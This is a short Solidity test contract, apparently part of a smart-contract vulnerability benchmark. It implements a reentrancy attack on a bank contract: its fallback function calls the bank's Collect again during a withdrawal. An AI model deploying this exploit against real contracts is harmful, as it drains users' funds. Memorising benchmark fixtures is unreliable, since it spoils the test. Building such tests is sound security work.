pragma solidity ^0.4.26;

interface IReentryBank {
    function Deposit() external payable;
    function Collect(uint256 _am) external payable;
    function SetLogFile(address _log) external;
}

// Test actor deployed beside an unchanged bank. It does not contain a
// collected amount, a minimum deposit, or any other case answer.
contract ReenteringDepositor {
    IReentryBank public bank;
    uint256 public donated;
    uint256 public requested;
    uint256 public callbacks;

    constructor(address _dao) public {
        bank = IReentryBank(_dao);
    }

    function configure() public {
        bank.SetLogFile(address(this));
    }

    function deposit() public payable {
        donated += msg.value;
        bank.Deposit.value(msg.value)();
    }

    function attack(uint256 amount) public {
        requested = amount;
        callbacks = 0;
        bank.Collect(amount);
    }

    function() external payable {
        callbacks += 1;
        if (requested > 0 && callbacks == 1) {
            bank.Collect(requested);
        }
    }
}
